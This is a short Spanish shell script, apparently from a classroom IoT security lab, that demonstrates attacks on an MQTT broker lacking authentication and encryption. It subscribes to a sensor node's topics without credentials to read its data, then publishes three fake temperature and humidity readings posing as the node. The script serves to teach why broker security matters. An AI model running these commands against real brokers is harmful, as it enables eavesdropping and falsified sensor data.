# Escenario ANTES: cliente sin usuario, sin clave y sin cifrado.
BASE=usc/iot/microclima/aula01/nodo01
echo "== 1. Espiar: leer datos del nodo sin credenciales"
mosquitto_sub -h mosquitto -p 1883 -t "$BASE/#" -v -C 3 -W 30
echo "== 2. Inyectar: publicar 3 lecturas falsas como si fuera el nodo"
for i in 1 2 3; do
  mosquitto_pub -h mosquitto -p 1883 -t "$BASE/telemetria" -m '{"temperatura":55.0,"humedad":20.0,"luz":100,"confort":"rojo"}' && echo "lectura falsa $i: ACEPTADA por el broker"
  sleep 1
done
